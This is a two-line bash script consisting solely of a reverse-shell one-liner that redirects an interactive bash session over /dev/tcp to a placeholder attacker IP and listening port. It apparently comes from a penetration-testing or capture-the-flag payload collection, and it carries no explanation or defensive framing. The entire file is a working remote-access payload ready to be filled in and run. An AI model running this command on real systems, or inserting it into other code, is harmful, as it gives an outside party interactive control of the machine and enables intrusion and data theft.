#!/bin/bash
bash -i >& /dev/tcp/<YourIP>/<ListenPort> 0>&1
